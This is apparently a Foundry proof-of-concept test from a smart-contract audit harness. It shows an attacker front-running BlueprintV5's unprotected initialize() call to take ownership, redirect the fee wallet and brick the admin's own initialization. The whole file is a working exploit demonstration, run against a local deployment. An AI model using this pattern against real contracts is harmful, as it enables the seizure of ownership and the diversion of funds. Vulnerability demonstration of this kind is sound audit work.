// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_199_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = makeAddr("attacker");
        _attacker(attacker);

        // Admin deploys a fresh BlueprintV5 (proxy setup pending initialization)
        BlueprintV5 fresh = new BlueprintV5();

        // Attacker front-runs the admin's initialize() transaction
        vm.prank(attacker);
        fresh.initialize();

        // Attacker is now owner: onlyOwner call succeeds for attacker
        vm.prank(attacker);
        fresh.setFeeCollectionWalletAddress(address(0xdead));
        assertEq(fresh.owner(), attacker, "attacker not owner");
        assertEq(fresh.feeCollectionWalletAddress(), address(0xdead), "attacker could not use onlyOwner");

        // Admin's own initialize() is now bricked (reinitializer(5) consumed)
        vm.prank(address(this));
        vm.expectRevert();
        fresh.initialize();

        assertTrue(true, "front-run initialize succeeded");
    }
}

